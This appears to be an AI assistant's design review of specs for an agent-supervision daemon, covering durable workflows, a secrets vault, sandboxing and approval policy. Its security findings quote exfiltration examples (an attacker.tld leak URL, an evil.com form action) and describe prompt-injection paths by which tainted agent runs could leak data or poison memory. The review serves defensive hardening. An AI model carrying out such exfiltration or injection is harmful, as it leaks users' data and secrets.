**Direct Recommendation:** Do **not** start Phase 0 from these specs as written. The core thesis—a host daemon supervising locked-down vendor CLIs behind an internal Cedar-gated MCP server, backed by PostgreSQL durable state, bi-temporal memory, capability-handled secrets, and OCI sandboxes—is sound, but the suite has **12 blocker-grade correctness, security, and license bugs** plus heavy v0.1 over-engineering (25 crates, Valkey/Redb/Qdrant/FerretDB sprawl). Rewrite Specs 01–10 to fix the blockers below, add the missing control-plane and agent-loop specs, trim v0.1 to ~12 PostgreSQL-backed crates, and build a vertical slice (`zaamin` + `munshi-mcp` + locked-down `claude`) first.

**Verification & Confidence Summary:** High confidence on Rust/SQL/crypto/systems analysis and CLI protocols. Verified locally on this Intel Mac (`x86_64-apple-darwin`): `agy 1.5.18 --help`, `agy acp --help`, `agy mcp add --help`, Antigravity built-in customization/hook/MCP docs (I am Antigravity), `claude 2.1.332 --help`, `codex 0.172.0 --help`, `codex exec --help`, `codex app-server --help`, `codex features list`, and `codex app-server generate-json-schema` (`v1/InitializeParams.json`, `v2/ThreadStartParams.json`, `v2/TurnStartParams.json`, `v2/ThreadTokenUsageUpdatedNotification.json`, `v2/AccountRateLimitsUpdatedNotification.json`), plus crates.io and vendor docs (`hnsw_rs`, `fastembed`/`ort`, `rmcp`, `cedar-policy`, `model2vec-rs`, `candle-transformers`, `@playwright/mcp`, `clickhouse/clickstack-local`, `ferretdb:2`). Unverified without starting live CLI sessions, installing tools, or running Docker: live keychain OAuth behavior of `claude --restricted`, internal non-feature-flagged read tools in `codex exec`, and `cargo deny` against a generated `Cargo.lock`.

---

## Part 1

### `CLAUDE.md`

- **[Blocker] Impossible token-accounting invariant** (`/Volumes/data/munshi/CLAUDE.md:43`)
  - **Why:** Requires every turn (`claude`, `codex`, `agy`) to emit exact `input_tokens`, `cached_input_tokens`, `output_tokens`, and `reasoning_tokens`. Verified: `claude -p --output-format stream-json` has no `reasoning_tokens` field; `agy acp` (ACP v1) `PromptResponse` carries only `stopReason` and `usage_update` reports context-window occupancy, not token counts (only `agy -p --output-format stream-json` emits `input_tokens`, `output_tokens`, `thinking_tokens`, `cache_read_tokens`).
  - **Fix:** Switch `agy` from `agy acp` to `agy -p --output-format stream-json`, and make `reasoning_tokens` (and unsupported counters) `Option<u64>` / ClickHouse `Nullable(UInt64)`.

- **[Blocker] Unachievable `<2s` debug unit-test & `95% --workspace --lib` coverage gates** (`/Volumes/data/munshi/CLAUDE.md:35-40, 55-56`)
  - **Why:** Debug (`opt-level = 0`) Argon2id (`64 MiB, t=3` ≈ 1–3s/call), 18× 5,000-vector HNSW recall runs (≈ 15–40s), and `proptest` suites exceed 2s by an order of magnitude. Meanwhile `--workspace --lib` includes thin I/O crates (`*-pg`, `*-redb`, `*-qdrant`, `munshi-sandbox`, `munshi-channels`) wrapping `sqlx`, `bollard`, and WebSockets that cannot reach 95% line coverage without Docker/DBs (forbidden at line 35).
  - **Fix:** Scope `>=92%` `--lib` coverage to pure-logic crates, inject fast test KDF/HNSW parameters in `--lib` with `[profile.test.package."*"] opt-level = 2`, and measure adapter coverage in `--test integration` (see Q17).

- **[Major] "Pure-Rust" claim contradicts `fastembed` (`ort` C++ FFI)** (`/Volumes/data/munshi/CLAUDE.md:5, 31`)
  - **Why:** `fastembed` links C++ ONNX Runtime (`ort`), uses `unsafe` FFI, and `ort` prebuilts on `x86_64-apple-darwin` have recurring linking/availability issues.
  - **Fix:** Scope `#![forbid(unsafe_code)]` explicitly to workspace crates and replace `fastembed` with pure-Rust `candle-transformers` / `model2vec-rs` in a separate embedder crate.

### `README.md`

- **[Minor] Phantom features (`engine-restate`, `OpenBao`)** (`/Volumes/data/munshi/README.md:9, 12`)
  - **Why:** Lists `--features engine-restate` and `OpenBao` (`MPL-2.0`), neither of which exists in `Cargo.toml` or Specs 01/04.
  - **Fix:** Remove unbuilt backend claims and finalize crate names before `git init`.

### `specs/00-WORKSPACE-AND-UNIX-DAG.md`

- **[Blocker] `deny.toml` rejects transitive TLS/crypto licenses in Phase 0** (`/Volumes/data/munshi/specs/00-WORKSPACE-AND-UNIX-DAG.md:125-126, 154, 159, 173-189`)
  - **Why:** `sqlx`, `reqwest`, `fred`, and `opentelemetry-otlp` with `rustls` pull `ring` (`OpenSSL`/BoringSSL notice) and `webpki-roots` (`CDLA-Permissive-2.0`, not `MPL-2.0`). `cargo deny check licenses` fails out of the box.
  - **Fix:** Allow `"CDLA-Permissive-2.0"` and `"OpenSSL"` (scoped to `ring`, or use `aws-lc-rs` + `rustls-native-certs`) in `deny.toml`.

- **[Major] `fastembed` coupled into `suraagh-hnsw`** (`/Volumes/data/munshi/specs/00-WORKSPACE-AND-UNIX-DAG.md:30, 132`)
  - **Why:** Bloats a pure geometric index crate with ONNX/HTTP model downloaders; `fastembed = "4"` is also stale.
  - **Fix:** Move embedders into `munshi-embed` (or `<vec>-embed`).

- **[Minor] Five duplicate `Clock`/`IdGen` traits** (`/Volumes/data/munshi/specs/00-WORKSPACE-AND-UNIX-DAG.md:41, 217-227`)
  - **Fix:** Add blanket `impl<F: Fn() -> i64 + Send + Sync + 'static> Clock for F` in each `*-core` crate, or share one zero-dep trait crate.

### `specs/01-ZAAMIN-DURABLE-ENGINE.md`

- **[Blocker] `WorkflowContext::awakeable` chicken-and-egg deadlock** (`/Volumes/data/munshi/specs/01-ZAAMIN-DURABLE-ENGINE.md:75, 85-89`)
  - **Why:** `awakeable()` returns `Result<(AwakeableId, T), ZaaminControl>`. When unresolved, it returns `Err(ZaaminControl::Suspend(...))` **before** yielding `AwakeableId`, making it impossible to send `AwakeableId` in the human approval card.
  - **Fix:** Split into `create_awakeable::<T>(name, timeout_ms) -> Result<(AwakeableId, AwakeableTicket<T>), ZaaminControl>` and `await_awakeable(ticket) -> Result<T, ZaaminControl>`.

- **[Blocker] Zombie-worker split-brain (missing lease fencing)** (`/Volumes/data/munshi/specs/01-ZAAMIN-DURABLE-ENGINE.md:52-65, 184-203`)
  - **Why:** After Worker A's lease expires and Worker B claims the run (line 196), a stalled Worker A resuming from GC/IO pause can still call `record_step`, `suspend_until`, or `complete_run` because no fencing token is checked.
  - **Fix:** Add `lease_epoch BIGINT NOT NULL DEFAULT 0` incremented on `claim_next_run`, pass `lease_epoch` to every mutating `JournalStore` call, and enforce `WHERE run_id = $1 AND status = 'Running' AND lease_epoch = $2` (`0 rows -> ZaaminError::LeaseLost`).

- **[Blocker] Lost-wakeup race if `resolve_awakeable` arrives before worker suspends** (`/Volumes/data/munshi/specs/01-ZAAMIN-DURABLE-ENGINE.md:11, 58-60`)
  - **Why:** If an approval arrives after `create_awakeable` commits and card is sent, but before the worker sets `zaamin_runs.status = 'SuspendedAwakeable'`, an unconditional status update overwrites the wakeup and hangs the run forever.
  - **Fix:** Add atomic `park_on_awakeable(run_id, lease_epoch, awk_id)` that sets `status = 'SuspendedAwakeable'` **only if** `zaamin_awakeables.status = 'Pending'`, else keeps `Queued`.

- **[Blocker] Awakeable timeouts are never claimed** (`/Volumes/data/munshi/specs/01-ZAAMIN-DURABLE-ENGINE.md:126-128, 148, 184-203`)
  - **Why:** `idx_zaamin_runs_claim` and the claim query omit `SuspendedAwakeable`, so expired `timeout_at_ms` promises never wake.
  - **Fix:** Set `zaamin_runs.next_poll_at_ms = timeout_at_ms` when parking on a bounded awakeable, include `(status = 'SuspendedAwakeable' AND next_poll_at_ms <= $2)` in index and claim SQL, and mark the awakeable `TimedOut` atomically.

- **[Major] Missing `release_object_lock`, async `LockGuard` drop hazard, and missing `cancel_run`** (`/Volumes/data/munshi/specs/01-ZAAMIN-DURABLE-ENGINE.md:40, 62, 93, 154-165`)
  - **Why:** `JournalStore` lacks `release_object_lock` and `cancel_run`; `Drop` cannot `.await` SQL; suspending on a multi-day `Awakeable` while holding a lock starves all `zaamin_lock_waiters`.
  - **Fix:** Add `release_object_lock` (waking FIFO waiter in one transaction) and `cancel_run`, auto-release locks on terminal states, and forbid holding `KeyedLock` across `SuspendedAwakeable`.

- **[Major] `sleep_ms` infinite loop on replay** (`/Volumes/data/munshi/specs/01-ZAAMIN-DURABLE-ENGINE.md:61, 91`)
  - **Why:** Without journaling `wake_at_ms` in `zaamin_steps` before parking, replaying `sleep_ms` after wakeup recomputes `now_ms + duration_ms` and sleeps forever.
  - **Fix:** Record `Timer { wake_at_ms }` in `zaamin_steps` on first entry and return `Ok(())` on replay once `now_ms >= wake_at_ms`.

### `specs/02-SURAAGH-VECTOR-ENGINE.md`

- **[Blocker] `hnsw_rs` mismatches overwrites, `Int8Scalar` calibration, `ArcSwap`, and determinism** (`/Volumes/data/munshi/specs/02-SURAAGH-VECTOR-ENGINE.md:10, 38, 109, 130-135`)
  - **Why:** `hnsw_rs` lacks point updates (upserts duplicate points unless old internal IDs are tombstoned), lacks `Clone` for `ArcSwap`, uses internal `unsafe` (`anndists`) and unseeded RNG, and per-collection `[min, max]` `Int8Scalar` calibration (line 38) is undefined on empty collections and clips on drift.
  - **Fix:** Implement ~700-LoC safe-Rust HNSW in `<vec>-hnsw` with seeded `ChaCha8Rng`, `PointId <-> u32` slot tombstoning on upsert, `RwLock`, and per-vector symmetric `absmax` `i8` quantization (`scale: f32` per vector).

- **[Major] `BIGSERIAL seq_no` drops updates on out-of-order commits and `UPSERT`** (`/Volumes/data/munshi/specs/02-SURAAGH-VECTOR-ENGINE.md:154-164`)
  - **Why:** Postgres allocates `BIGSERIAL` before commit (if `11` commits before `10`, watermark `11` skips `10` forever), and `ON CONFLICT DO UPDATE` does not advance `BIGSERIAL` automatically.
  - **Fix:** Cut multi-process replica tailing in v1 (single host `munshid` holds one in-RAM index).

- **[Minor] `FieldCondition::Prefix` missing from enum** (`/Volumes/data/munshi/specs/02-SURAAGH-VECTOR-ENGINE.md:9, 71-76`)
  - **Fix:** Add `Prefix { key: String, prefix: String }`.

### `specs/03-SILSILA-BITEMPORAL-GRAPH.md`

- **[Blocker] Contradiction Rule corrupts both `ActiveAt` historical recall and `LedgerAsOf` time-travel** (`/Volumes/data/munshi/specs/03-SILSILA-BITEMPORAL-GRAPH.md:66-77`)
  - **Why:** (1) Setting `invalidated_at_ms = now_ms` when a `FunctionalSingle` value changes hides the prior edge from `ActiveAt { valid_ms: last_year }` (`invalidated_at_ms.is_none()`, line 73), erasing real-world history. (2) Mutating `old_edge.valid_until_ms = new_edge.valid_from_ms` in place overwrites what the agent believed before `now_ms`, corrupting `LedgerAsOf`. (3) Mutating `recorded_at_ms` on `old_dst == new_dst` (line 69) erases prior knowledge from `LedgerAsOf`.
  - **Fix:** Make `valid_from_ms`, `valid_until_ms`, and `tx_from_ms` immutable; close `tx_until_ms = now_ms` and insert a trimmed historical row `[V_old, V_new)` alongside `[V_new, None)` on state transitions (see Q6).

- **[Major] `<200µs` 20-iteration PageRank and full-graph `ArcSwap` clone fail at 100k nodes / 500k edges** (`/Volumes/data/munshi/specs/03-SILSILA-BITEMPORAL-GRAPH.md:3, 82-86`)
  - **Why:** $20 \times 500\text{k} = 10^7$ edge visits take ~25–60 ms, and cloning 600k `String`/`BTreeMap` structs on every write stalls writers.
  - **Fix:** Use Forward Push (`epsilon = 1e-4`, `<500µs` p99) and `Arc`-wrapped payloads inside `RwLock<GraphArena>`.

- **[Major] Uncoordinated dual write in `munshi-memory`** (`/Volumes/data/munshi/specs/03-SILSILA-BITEMPORAL-GRAPH.md:138`)
  - **Fix:** Add `embedded_at_ms BIGINT` on `silsila` tables and reconcile unembedded items asynchronously.

### `specs/04-TIJORI-CAPABILITY-VAULT.md`

- **[Blocker] Secret version rollback hole & incompatible passphrase/`age` KEK hierarchy** (`/Volumes/data/munshi/specs/04-TIJORI-CAPABILITY-VAULT.md:10, 13-17, 134-137`)
  - **Why:** Unauthenticated `is_active` lets a Postgres writer reactivate revoked `version = 1` rows (whose row AAD still matches `version = 1`); direct Argon2id passphrase `KEK` vs `age` key produces two different keys.
  - **Fix:** Wrap a random 256-bit Master Key (`MK`) in `tijori_key_slots`, and authenticate `(workspace_id, handle, active_version, min_version)` with an `MK`-keyed MAC in `tijori_secret_heads`.

- **[Major] Non-canonical JSON AAD, `*.githubusercontent.com` exfiltration pin, and `page.url()`-only check** (`/Volumes/data/munshi/specs/04-TIJORI-CAPABILITY-VAULT.md:14-17, 85-93`)
  - **Why:** JSON key/array ordering makes AAD brittle; `*.githubusercontent.com` matches attacker repos; checking only `page.url()` misses cross-origin `<iframe>`s and `<form action="https://evil.com">`.
  - **Fix:** Use length-prefixed binary AAD, ban PSL and shared-tenant wildcards, and verify `frame.url()`, `form.action`, and `input[type=password]`.

- **[Major] False "zero-knowledge" / zeroization claims vs `SecretScrubber`, and stateless chunk boundary misses** (`/Volumes/data/munshi/specs/04-TIJORI-CAPABILITY-VAULT.md:1, 23-24, 94`)
  - **Fix:** Rename to **"LLM-blind capability vault"**, document that `AhoCorasick` retains secret patterns in RAM while unsealed, and implement a stateful `ScrubStream` with a `max_encoded_secret_len - 1` overlap buffer.

### `specs/05-SUBSCRIPTION-MULTIPLEXER-AND-MCP.md`

- **[Blocker] Broken CLI tool lockdown & wrong wire protocol details** (`/Volumes/data/munshi/specs/05-SUBSCRIPTION-MULTIPLEXER-AND-MCP.md:47, 58-70`)
  - **Why (verified):**
    1. `claude` `--disallowedTools "Bash,Edit,Write,WebFetch,WebSearch"` leaves `Read`, `Glob`, `Grep`, `Agent`, `Skill`, `NotebookEdit` active on the host filesystem and loads user settings/hooks/`CLAUDE.md`.
    2. `codex app-server` is `[experimental]`, `InitializeParams` has **no** MCP config field, and built-in features (`shell_tool`, `unified_exec`, `browser_use`, `computer_use`, `view_image`, `plugins`, `hooks`) default to ON.
    3. `agy acp` requires `--process-per-session` for session HTTP MCP servers, lacks `--settings`/`--model`/`--mode`, omits token usage, and auto-allows workspace `read_file`.
  - **Fix:** Use the verified CLI configurations in Q11 (including `agy -p --output-format stream-json`).

- **[Blocker] Holding MCP calls open across multi-day `Awakeable` approvals fails on timeouts and restarts** (`/Volumes/data/munshi/specs/05-SUBSCRIPTION-MULTIPLEXER-AND-MCP.md:11-12`)
  - **Why:** Vendor CLIs abort HTTP MCP calls after 60–300s, and OS subprocesses cannot be dehydrated to Postgres.
  - **Fix:** Hold `ASK` at most 20s; if unresolved, return `PENDING_HUMAN_APPROVAL` to end the turn cleanly and park in `zaamin` (see Q10).

- **[Blocker] Invented Antigravity ToS "interactive vs unattended" distinction** (`/Volumes/data/munshi/specs/05-SUBSCRIPTION-MULTIPLEXER-AND-MCP.md:71-73`)
  - **Why:** Antigravity Terms/FAQ prohibit wrapping `agy` inside third-party agents under consumer plans regardless of whether a human or cron triggered the turn.
  - **Fix:** Default consumer-OAuth `agy` to **OFF** (`enabled = false`), supporting `GEMINI_API_KEY` or an explicit operator ToS risk override.

- **[Minor] `/run/munshi/mcp.sock` fails on macOS** (`/Volumes/data/munshi/specs/05-SUBSCRIPTION-MULTIPLEXER-AND-MCP.md:9`)
  - **Fix:** Use loopback `http://127.0.0.1:<ephemeral_port>/mcp` with Bearer token only.

### `specs/06-SANDBOX-PLAYWRIGHT-AND-EGRESS.md`

- **[Blocker] Host `munshid` cannot reach `sandbox_internal` containers on macOS, and proxy hostnames conflict** (`/Volumes/data/munshi/specs/06-SANDBOX-PLAYWRIGHT-AND-EGRESS.md:31, 50`)
  - **Why:** `sandbox_internal` (`internal: true`) has no host routing (especially inside macOS Colima/Podman Linux VMs), and `munshi-egress:3128` / `host-egress:3128` is missing from `docker-compose.yml`.
  - **Fix:** Drive containers over `bollard` `create_exec` stdio and add a dual-homed `egress-relay` compose service forwarding `3128 -> host.docker.internal:<port>`.

- **[Major] Playwright `.zip` traces & screenshots leak filled secrets** (`/Volumes/data/munshi/specs/06-SANDBOX-PLAYWRIGHT-AND-EGRESS.md:55-59`)
  - **Fix:** Apply `-webkit-text-security: disc`, pause trace snapshot/HAR capture during `browser_fill_secret`, and scrub `.zip` metadata through `SecretScrubber`.

### `specs/07-POLICY-APPROVALS-AND-BUDGETS.md`

- **[Blocker] Tainted runs can exfiltrate data via `allow_safe_web_reads` (`domains = ["*"]`)** (`/Volumes/data/munshi/specs/07-POLICY-APPROVALS-AND-BUDGETS.md:51-53, 77-81`)
  - **Why:** Leaves `http_get` and `browser_read` set to `ALLOW` for `*` after `tainted_untrusted_input == true`, enabling `GET https://attacker.tld/leak?d=...`.
  - **Fix:** Require `ASK` on `http_get` / `browser_read` to any domain not contacted prior to taint (or not in `trusted_read_domains`).

- **[Major] Multi-permit `@ask` collision breaks `AlwaysAllowScoped`** (`/Volumes/data/munshi/specs/07-POLICY-APPROVALS-AND-BUDGETS.md:12-16, 83-87, 97`)
  - **Fix:** Define explicit permit-partition + taint step-up precedence (see Q13).

### `specs/08-AUDIT-LEDGER-AND-CLICKSTACK.md`

- **[Blocker] False SSPL-free claims: `clickstack-local` ships MongoDB, and `ferretdb:2` fails on stock Postgres 17** (`/Volumes/data/munshi/specs/08-AUDIT-LEDGER-AND-CLICKSTACK.md:9-10`)
  - **Why (verified):** `clickhouse/clickstack-local` bundles **MongoDB (SSPL)** inside the container; `ghcr.io/ferretdb/ferretdb:2` requires `ghcr.io/ferretdb/postgres-documentdb:17` and fails on `postgres:17-alpine`.
  - **Fix:** Use `clickhouse/clickhouse-server:25.3-alpine` + `otel/opentelemetry-collector-contrib` (`Apache-2.0`) without `clickstack-local`, or make `postgres-documentdb` + `ferretdb:2` an optional profile.

- **[Major] Unkeyed `SHA256` audit chain is forgeable by any DB writer and lacks insert serialization** (`/Volumes/data/munshi/specs/08-AUDIT-LEDGER-AND-CLICKSTACK.md:102-106`)
  - **Fix:** Switch to `HMAC-SHA256` keyed from `tijori`'s Master Key over length-prefixed fields under a serialized table/advisory lock.

### `specs/09-HARM-UI-AND-CHANNELS.md`

- **[Major] Missing chat sender allowlists** (`/Volumes/data/munshi/specs/09-HARM-UI-AND-CHANNELS.md:32-52`)
  - **Why:** Unauthenticated Telegram/Discord/Slack users could trigger runs or resolve approval cards.
  - **Fix:** Enforce explicit platform `allowed_user_ids` mapped to `ActorId`s (deny-by-default).

- **[Minor] CSP blocks HTMX inline indicator styles; `broadcast` drops lagged SSE events** (`/Volumes/data/munshi/specs/09-HARM-UI-AND-CHANNELS.md:16, 24`)
  - **Fix:** Set `<meta name="htmx-config" content='{"includeIndicatorStyles":false,"allowEval":false}'>` and emit full-fragment resync on `RecvError::Lagged`.

### `specs/10-DOCKER-COMPOSE-AND-OPS.md`

- **[Blocker] `ipc: host` breaks isolation, `host-egress` is missing, and `clickstack-local:latest` ships MongoDB** (`/Volumes/data/munshi/specs/10-DOCKER-COMPOSE-AND-OPS.md:64, 91, 108`)
  - **Fix:** Replace `ipc: host` with `shm_size: "2gb"`, add `read_only: true` + `mem_limit` + `pids_limit` to `munshi-browser`, define `egress-relay`, and drop `clickstack-local:latest`.

### `specs/11-PHASED-CLAUDE-CODE-PROMPTS.md`

- **[Major] Engines-first build order defers highest-risk CLI/MCP/sandbox integration to Phase 7 and omits `0005` DDL** (`/Volumes/data/munshi/specs/11-PHASED-CLAUDE-CODE-PROMPTS.md:14, 23-92`)
  - **Fix:** Write `0005_munshi_control_plane.sql` and the agent-loop spec first, trim `redb`/`qdrant`/Valkey from v0.1, and build a vertical slice in Stage 1.

---

## Part 2

### Q1 — Durable engine API (`zaamin`, Spec 01)
**Recommendation:** `WorkflowContext::awakeable` is unworkable because returning `Err(ZaaminControl::Suspend)` prevents workflow code from obtaining `AwakeableId` to send the approval card. Split it into `create_awakeable::<T>(name, timeout_ms) -> Result<(AwakeableId, AwakeableTicket<T>), ZaaminControl>` and `await_awakeable(ticket) -> Result<T, ZaaminControl>`. Add monotonic `lease_epoch` fencing, atomic `park_on_awakeable`, awakeable timeout claiming, `release_object_lock`, `cancel_run`, and `workflow_version` to `JournalStore`.

**Reasoning:** `create_awakeable` persists/replays `AwakeableId` first so `ctx.step("notify", ...)` can deliver the card before `await_awakeable` parks. For `JournalStore` correctness: (1) *zombie workers* require incrementing `lease_epoch` on every `claim_next_run` and verifying `WHERE run_id = $1 AND lease_epoch = $2` on every write (`LeaseLost` on mismatch); (2) *early resolve* requires `park_on_awakeable` to check `zaamin_awakeables.status == 'Pending'` atomically before setting `SuspendedAwakeable`; (3) *awakeable timeouts* require copying `timeout_at_ms` to `next_poll_at_ms` and claiming expired `SuspendedAwakeable` runs into `TimedOut`; (4) *locks/cancellation* require explicit `release_object_lock` (promoting FIFO `zaamin_lock_waiters`), auto-release on terminal states, forbidding `Awakeable` parks while holding a lock, and `cancel_run`; (5) *code changes* require `workflow_version` on `zaamin_runs` to route or drain suspended runs cleanly.

**Confidence:** High.
**Would change my mind:** Nothing; returning `AwakeableId` only inside `Ok((id, val))` is a logical deadlock.

### Q2 — Non-idempotent steps (`zaamin`, Spec 01)
**Recommendation:** State plainly that `zaamin` guarantees **at-least-once step execution with at-most-once journal commit**, not magic exactly-once external mutations across mid-step `SIGKILL`. Expose a deterministic `ctx.idempotency_key()` (`HMAC(run_id, step_seq, step_name)`) to step closures, and add `ctx.step_at_most_once(name, f)` which commits an intent row (`outcome = 'Started'`) *before* invoking `f` and parks for operator/probe reconciliation if seen on crash replay.

**Reasoning:** External browsers and non-transactional APIs cannot join a PostgreSQL transaction. Pre-logging `Started` turns a blind post-crash duplicate submission (double payment or duplicate message) into an explicit `UncertainStepOutcome` state that runs an optional read-only verification probe or asks the human before re-executing.

**Confidence:** High.
**Would change my mind:** Only if all external side effects supported two-phase commit (impossible for web automation).

### Q3 — Valkey and multi-worker (Specs 00, 01, 02, 03)
**Recommendation:** Make PostgreSQL `LISTEN/NOTIFY` (plus a 2s fallback poll and a Postgres `provider_cooldowns` table) the default and make Valkey an optional adapter omitted from v1. Drop multi-process `munshid` and `BIGSERIAL seq_no` replica tailing completely in v1; run one multi-threaded `munshid` process on the host.

**Reasoning:** `munshid` is pinned to the single host holding local CLI logins (64 GB RAM, 16 threads), where Postgres `LISTEN/NOTIFY` wakes workers in `<1ms` without running or securing Valkey. Multi-process `BIGSERIAL` tailing (`seq_no > watermark`) is **unsound** because Postgres allocates sequence numbers before commit (out-of-order commits permanently skip rows) and `ON CONFLICT DO UPDATE` does not advance `BIGSERIAL` without explicit `nextval()`. One `munshid` process running concurrent Tokio tasks shares one in-RAM HNSW and `silsila` arena with zero replication lag or duplicate RAM.

**Confidence:** High.
**Would change my mind:** Moving to stateless multi-host cloud workers (incompatible with host-authenticated subscription CLIs).

### Q4 — Vector index (`suraagh`, Spec 02)
**Recommendation:** Implement HNSW from first principles in `<vec>-hnsw` (~700 LoC safe Rust) rather than wrapping `hnsw_rs`. Guard mutations with `RwLock` (or an `ArcSwap` compacted base + small `<512`-point brute-force delta buffer), not full-index `ArcSwap` clones on write. Move the 18-case 5,000×128 Recall@10 gate to an `opt-level >= 2` test target, keeping a 300×32 recall smoke test inside the `<2s` `--lib` suite.

**Reasoning:** `hnsw_rs` uses `unsafe` (`anndists`), unseeded RNG, no `Clone`, no point-overwrite slot tombstoning, and compile-time scalar types incompatible with unified `f32`/`f16`/`i8` two-stage rescoring. First-principles HNSW enforces `#![forbid(unsafe_code)]`, seeded `ChaCha8Rng` determinism, native `RoaringBitmap` tombstones + filter traversal, and per-vector symmetric `absmax` `i8` scaling (fixing Spec 02's broken empty-collection `[min, max]` calibration). Full-graph cloning on every write is $O(N)$, and 18× 5,000-point HNSW builds in debug `opt-level = 0` take ~15–35s on Intel x86_64.

**Confidence:** High.
**Would change my mind:** Dropping `#![forbid(unsafe_code)]`, deterministic builds, and `i8`/`f16` rescoring simultaneously.

### Q5 — Local embeddings (Spec 02)
**Recommendation:** Default to **`candle-transformers` running `BAAI/bge-small-en-v1.5` (384-dim)** on this Intel Mac, with **`model2vec-rs` (`potion-base-8M`, 256-dim, MIT)** as a sub-millisecond lightweight option—not `fastembed`/`ort`. Keep only the zero-I/O `Embedder` trait in `<vec>-core` and put model runners in a dedicated `munshi-embed` crate.

**Reasoning:** `fastembed` wraps C++ ONNX Runtime (`ort`), breaking pure-Rust goals and risking `x86_64-apple-darwin` prebuilt dylib issues. Pure-Rust `candle-transformers` (`MIT OR Apache-2.0`) runs 33M-param `bge-small-en-v1.5` ~3× faster on Intel AVX2 CPU than 109M-param `bge-base` at half the vector storage cost, while `model2vec-rs` provides instant static embeddings for tests/low-CPU setups. Isolating `munshi-embed` keeps `<vec>-hnsw` pure and offline.

**Confidence:** High.
**Would change my mind:** Day-1 non-English corpus dominance (swap default model weights to `multilingual-e5-small` on the same `candle` runner).

### Q6 — Bi-temporal model (`silsila`, Spec 03)
**Recommendation:** The Contradiction Invalidation Rule is incorrect: it breaks both `ActiveAt(last_year)` and `LedgerAsOf(past_ledger, future_valid)`. Use an **immutable-row append-only bi-temporal model** where only `tx_until_ms` ever mutates (`None -> Some(now_ms)`). Move `Cardinality` to a per-predicate registry and support **`FactObject::Node(NodeId) | FactObject::Literal(Value)`**.

**Reasoning:**
1. *Smallest correct model:* Every edge row has immutable `[valid_from_ms, valid_until_ms)` and `[tx_from_ms, tx_until_ms)`.
   - On `FunctionalSingle` update `(src, pred, new_obj, valid_from = V_new)` at `T_now`: for any active row `R` (`tx_until_ms IS NULL`) overlapping `[V_new, ∞)`, set `R.tx_until_ms = Some(T_now)` (preserving `R.valid_until_ms` for `LedgerAsOf`!); if `R.valid_from_ms < V_new`, insert `R_trimmed` (`[R.valid_from_ms, Some(V_new))`, `tx_from_ms = T_now`, `tx_until_ms = None`); insert `R_new` (`[V_new, None)`, `tx_from_ms = T_now`, `tx_until_ms = None`).
   - On false-belief retraction: set `R.tx_until_ms = Some(T_now)` with no `R_trimmed`.
   - Unified predicate (`ActiveAt(v)` = `LedgerAsOf { ledger_ms: i64::MAX, valid_ms: v }`): `tx_from_ms <= ledger_ms && tx_until_ms.map_or(true, |u| ledger_ms < u) && valid_from_ms <= valid_ms && valid_until_ms.map_or(true, |u| valid_ms < u)`.
2. *Schema:* Edge-level `Cardinality` lets callers disagree on the same predicate. Node-only targets turn scalar values (`"true"`, `"v1.0"`, `"USD"`) into super-hubs that distort PageRank.

**Confidence:** High.
**Would change my mind:** Nothing; mutating `valid_until_ms` in place provably falsifies historical `LedgerAsOf` queries.

### Q7 — Personalized PageRank (`silsila`, Spec 03)
**Recommendation:** `<200µs` is impossible for 20-iteration power iteration on 100k nodes / 500k edges (~25–60 ms). Specify **Forward Push (`epsilon = 1e-4`, `alpha = 0.15`)** with a **`<500µs` p99** target up to 100k nodes / 500k edges, and replace full-graph `ArcSwap` cloning on every write with `Arc`-shared payloads behind `RwLock<GraphArena>`.

**Reasoning:** Power iteration scans $10^7$ edges per query regardless of seed locality; Forward Push explores only the high-residual neighborhood around the 20 seed nodes in $O(1 / (\alpha \epsilon))$ work independent of graph size. Cloning 600k `GraphNode`/`BiTemporalEdge` heap allocations per write wastes tens of milliseconds and megabytes; `RwLock` over `Arc` payloads gives microsecond writes and sub-500µs reads.

**Confidence:** High.
**Would change my mind:** Hard-capping workspaces at `<= 2,000` edges.

### Q8 — Memory composition (`munshi-memory`, Spec 03 §4)
**Recommendation:** Synchronize graph and vector writes via a **PostgreSQL outbox column (`embedded_at_ms`)** on `silsila` tables reconciled asynchronously into `<vec>`. Embed **entity summaries, verbalized facts, and free-text episodic notes**. Add **lexical search via PostgreSQL `tsvector` GIN + `pg_trgm`** fused with vector + PageRank via Reciprocal Rank Fusion (RRF), and quarantine memories written during tainted runs as `TrustLevel::UntrustedExternal`.

**Reasoning:** Outbox reconciliation heals crashes between Postgres and in-RAM HNSW without 2PC. Agents need episodic notes alongside triples, and dense vectors miss exact identifiers, error codes, SHAs, and invoice IDs—Postgres FTS + RRF (`1/(60 + rank)`) fixes lexical recall with zero new dependencies. Tagging tainted memories prevents indirect prompt injections from overwriting trusted `Operator` facts or injecting persistent instructions into future clean runs.

**Confidence:** High.
**Would change my mind:** Running `<vec>` without PostgreSQL (not applicable in `munshid`).

### Q9 — Vault (`tijori`, Spec 04)
**Recommendation:** Generate a random 256-bit Master Key (`MK`) wrapped in key slots (`passphrase`, `age`, OS keychain), switch AAD to length-prefixed binary encoding, and authenticate `(handle, active_version, min_version)` in an `MK`-MACed `tijori_secret_heads` table to stop version rollback. Block PSL/shared-tenant wildcards (`*.githubusercontent.com`), validate `frame.url()` + `form.action` + `input[type=password]` on `browser_fill_secret`, use a sliding-window `ScrubStream`, support Keychain/`age`/manual unseal, and rename "zero-knowledge" to **"LLM-blind capability vault"**.

**Reasoning:** Key slots allow passphrase rotation and multi-mode reboot unseal (macOS Keychain on desktop, `0400` `age` key on headless Linux, or manual unseal parking dependent runs on a `zaamin` awakeable) without re-wrapping secrets. Without `tijori_secret_heads`, a DB writer can flip unauthenticated `is_active = true` on a revoked version. Top-level `page.url()` misses cross-origin iframes and form-action hijacks. Finally, `AhoCorasick` retains plaintext/Base64/URL-encoded secret patterns in heap RAM without `Zeroize`, so "zero-knowledge" is false; a `max_encoded_secret_len - 1` overlap buffer prevents chunk-split leaks.

**Confidence:** High.
**Would change my mind:** Replacing `AhoCorasick` with fixed-width rolling HMAC hashes (trading variable-encoding coverage for zero plaintext patterns in RAM).

### Q10 — Approval while a vendor CLI turn is live (Specs 01, 05, 07)
**Recommendation:** Hold an `ASK` MCP call open for at most **20 seconds** (fast path); if unresolved or shutting down, return structured `PENDING_HUMAN_APPROVAL` so the CLI turn finishes cleanly, dehydrate the workflow in `zaamin` (`0 RAM`), and start a new turn once approved. Journal every MCP tool call individually (`Started` / `Completed`) per turn in PostgreSQL so mid-turn daemon crashes never silently re-run completed side effects.

